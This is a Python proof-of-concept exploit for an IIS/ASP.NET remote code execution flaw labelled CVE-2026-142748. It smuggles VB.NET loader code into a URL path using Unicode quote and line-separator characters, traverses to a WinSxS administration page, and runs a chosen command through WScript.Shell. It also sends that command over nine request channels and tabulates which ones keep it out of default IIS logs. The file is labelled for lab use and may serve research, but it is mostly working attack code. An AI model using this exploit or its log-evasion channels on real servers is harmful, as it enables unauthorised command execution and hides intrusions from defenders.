#!/usr/bin/env python3
"""NemesIIS (CVE-2026-142748) channel demo - lab proof of concept.

The exploit always lives in the URL path: a cookieless token, a broken-out
#ExternalSource file name, and a "..." traversal to a WinSxS .aspx page that ASP.NET
compiles as VB.NET. The injected VB is only a loader - it says WHERE to read the command
from. This script sends one request per channel, all running the same harmless command
(default: whoami), and prints the server's response next to where the command shows up in
the IIS log, so the behaviour of each technique can be compared.

Channels:
  path (literal)    command written straight into the loader - fully visible in the log
  path (reversed)   command obfuscated with StrReverse - visible but not keyword-searchable
  query string      loader reads Request.QueryString("q") - command lands in cs-uri-query
  header X-Cmd      loader reads Request.Headers("X-Cmd") - not in a default IIS log
  User-Agent        loader reads Request.UserAgent - lands in cs(User-Agent)
  Referer           loader reads Request.Headers("Referer") - lands in cs(Referer)
  cookie            loader reads Request.Cookies("s") - not in a default IIS log
  POST form field   loader reads Request.Form("c") - not in a default IIS log
  POST raw body     loader reads the request body - not in a default IIS log

Every request goes through an HTTP proxy (default 127.0.0.1:8080, e.g. Burp) so the raw
requests can be inspected; pass --no-proxy to send them straight to the target. Python 3
standard library only. Run it only against a lab server you are authorised to test.

Examples:
  python3 nemesiis_channel_demo.py 20.91.211.241
  python3 nemesiis_channel_demo.py 20.91.211.241 --command hostname
  python3 nemesiis_channel_demo.py 20.91.211.241 --proxy 127.0.0.1:8081
  python3 nemesiis_channel_demo.py 20.91.211.241 --no-proxy
  python3 nemesiis_channel_demo.py 20.91.211.241 --only "cookie,POST raw body"
"""
import argparse
import random
import socket
import string

LS = chr(0x2028)  # U+2028 LINE SEPARATOR -> VB newline
LQ = chr(0x201C)  # U+201C LEFT DOUBLE QUOTATION MARK -> VB string quote
RQ = chr(0x201D)  # U+201D RIGHT DOUBLE QUOTATION MARK -> breaks out of #ExternalSource


def enc(s: str) -> str:
    """URL-encode only what is necessary, to keep the segment as short as possible."""
    out = []
    for ch in s:
        if ch == LQ:
            out.append("%E2%80%9C")
        elif ch == RQ:
            out.append("%E2%80%9D")
        elif ch == LS:
            out.append("%E2%80%A8")
        elif ch == " ":
            out.append("%20")
        elif ch == "#":
            out.append("%23")
        elif ord(ch) < 128:
            out.append(ch)
        else:
            out.append("%%%02X" % ord(ch))
    return "".join(out)


def dechunk(resp: str) -> str:
    """Strip HTTP headers and chunked framing, returning the body."""
    if "\r\n\r\n" not in resp:
        return ""
    head, body = resp.split("\r\n\r\n", 1)
    if "transfer-encoding: chunked" in head.lower():
        out, pos = [], 0
        while pos < len(body):
            eol = body.find("\r\n", pos)
            if eol < 0:
                break
            try:
                n = int(body[pos:eol].strip(), 16)
            except ValueError:
                break
            if n == 0:
                break
            out.append(body[eol + 2:eol + 2 + n])
            pos = eol + 2 + n + 2
        return "".join(out)
    return body


# default.aspx of the ASP.NET Web Administration Tool, carried in WinSxS and compiled as
# VB.NET. The folder name depends on the server build; list the candidates on the target
# with:  dir C:\\Windows\\WinSxS\\*aspnet_webadmin_b03f*
DEFAULT_WINSXS = "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_a7c19c2403ed1c0f"
DEFAULT_USER_AGENT = "lab-hidden-command-test"
HEADER = "%-16s %-6s %-6s %-34s %s"

# Where each channel's command ends up in a default IIS W3C log. "-" means the command
# itself never reaches the log; only the loader in the path does.
LOG_LOCATION = {
    "path (literal)": "cs-uri-stem (loader and command, readable)",
    "path (reversed)": "cs-uri-stem (loader and command, obfuscated)",
    "query string": "cs-uri-query",
    "header X-Cmd": "- (request headers are not logged)",
    "User-Agent": "cs(User-Agent)",
    "Referer": "cs(Referer)",
    "cookie": "- (the Cookie header is not logged by default)",
    "POST form field": "- (the request body is not logged)",
    "POST raw body": "- (the request body is not logged)",
}

parser = argparse.ArgumentParser(description="NemesIIS CVE-2026-142748 channel demo (lab use only)")
parser.add_argument("target", help="target host or IP of the lab server")
parser.add_argument("--port", type=int, default=80, help="target HTTP port (default 80)")
parser.add_argument("--command", default="whoami", help="command to run on the target (default whoami)")
parser.add_argument("--proxy", default="127.0.0.1:8080", help="proxy host:port (default 127.0.0.1:8080)")
parser.add_argument("--no-proxy", action="store_true", help="send straight to the target, no proxy")
parser.add_argument("--winsxs", default=DEFAULT_WINSXS, help="WinSxS carrier folder name")
parser.add_argument("--only", default=None, help="comma separated channel names to run (default all)")
args = parser.parse_args()

TARGET_HOST = args.target
TARGET_PORT = args.port
PROXY = None if args.no_proxy else args.proxy
COMMAND = args.command
WINSXS = args.winsxs
ONLY = args.only.split(",") if args.only else None


def quoted(text):
    """VB string literal with the Unicode quotes that survive in a file name."""
    return LQ + text + RQ


def build_path(command_source, extra_query=""):
    """command_source: VB expression that returns the command string at run time."""
    vb = LS.join([
        ":" + RQ + ",1)", "#If P=0", "End Sub", "Shared Sub New",
        "Dim c=HttpContext.Current",
        "c.Response.Write(CreateObject(" + quoted("WScript.Shell") + ").Exec(" + command_source
        + ").StdOut.ReadAll):c.Response.End",
        "End Sub", "Sub R(__ctrl)", "#Const P=1", "#EndIf", "'",
    ])
    # Limits seen in the lab for the first path segment (uniq + VB code): above 260 characters
    # HTTP.sys answers 400 (UrlSegmentMaxLength), from 256 to 260 ASP.NET answers 404 (the segment
    # becomes one NTFS name, 255 characters at most). The prefix is shortened to make the code fit.
    code_length = len(vb.replace(LS, "L").replace(LQ, "Q").replace(RQ, "Q"))
    uniq_length = min(6, 255 - code_length)
    if uniq_length < 2:
        print("warning: VB code has %d characters, no room for a unique prefix" % code_length)
        uniq_length = 2
    uniq = "".join(random.choices(string.ascii_letters, k=uniq_length))
    path = ("/(X(A))/" + uniq + enc(vb)
            + "/.../.../.../.../.../.../.../.../Windows/WinSxS/" + WINSXS
            + "/default.aspx/ssssssssssssssssssssssssssssssssssssssssss/"
            + "..?\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..?x" + extra_query)
    return uniq, path


def send(method, path, extra_headers=(), body=b"", content_type=None, user_agent=DEFAULT_USER_AGENT):
    if PROXY:
        connect_to = (PROXY.split(":")[0], int(PROXY.split(":")[1]))
        request_target = "http://%s:%d%s" % (TARGET_HOST, TARGET_PORT, path)
    else:
        connect_to = (TARGET_HOST, TARGET_PORT)
        request_target = path
    host_header = TARGET_HOST if TARGET_PORT == 80 else "%s:%d" % (TARGET_HOST, TARGET_PORT)
    lines = ["%s %s HTTP/1.1" % (method, request_target), "Host: " + host_header,
             "User-Agent: " + user_agent, "Connection: close"] + list(extra_headers)
    if body:
        lines += ["Content-Type: " + content_type, "Content-Length: %d" % len(body)]
    sock = socket.create_connection(connect_to, timeout=40)
    sock.sendall(("\r\n".join(lines) + "\r\n\r\n").encode("latin-1") + body)
    chunks = []
    try:
        while True:
            data = sock.recv(65536)
            if not data:
                break
            chunks.append(data)
    except socket.timeout:
        pass
    sock.close()
    response = b"".join(chunks).decode("latin-1", "replace")
    return response.split("\r\n")[0], dechunk(response).strip()


FORM = "application/x-www-form-urlencoded"
RAW_BODY = "New IO.StreamReader(c.Request.InputStream).ReadToEnd"

# name, method, VB expression for the command, keyword arguments for send(), extra query
TESTS = [
    ("path (literal)", "GET", quoted(COMMAND), {}, ""),
    ("path (reversed)", "GET", "StrReverse(" + quoted(COMMAND[::-1]) + ")", {}, ""),
    ("query string", "GET", "(c.Request.QueryString(" + quoted("q") + "))", {}, "&q=" + COMMAND),
    ("header X-Cmd", "GET", "c.Request.Headers(" + quoted("X-Cmd") + ")", {"extra_headers": ["X-Cmd: " + COMMAND]}, ""),
    ("User-Agent", "GET", "c.Request.UserAgent", {"user_agent": COMMAND}, ""),
    ("Referer", "GET", "c.Request.Headers(" + quoted("Referer") + ")", {"extra_headers": ["Referer: " + COMMAND]}, ""),
    ("cookie", "GET", "c.Request.Cookies(" + quoted("s") + ").Value", {"extra_headers": ["Cookie: s=" + COMMAND]}, ""),
    ("POST form field", "POST", "(c.Request.Form(" + quoted("c") + "))",
     {"body": ("c=" + COMMAND).encode(), "content_type": FORM}, ""),
    ("POST raw body", "POST", RAW_BODY, {"body": COMMAND.encode(), "content_type": "text/plain"}, ""),
]

RESULTS = []
print(HEADER % ("channel", "method", "uniq", "status", "where the command lands in the IIS log"))
print(HEADER % ("-------", "------", "----", "------", "--------------------------------------"))
for name, method, command_source, send_arguments, extra_query in TESTS:
    if ONLY and name not in ONLY:
        continue
    uniq, path = build_path(command_source, extra_query)
    try:
        status, output = send(method, path, **send_arguments)
    except OSError as error:
        status, output = "connection error: %s" % error, ""
    print(HEADER % (name, method, uniq, status, LOG_LOCATION.get(name, "?")))
    print("    server response: %r" % output)
    RESULTS.append(uniq)
print()
print("uniq prefixes of this run (search for them in the IIS log): " + ",".join(RESULTS))
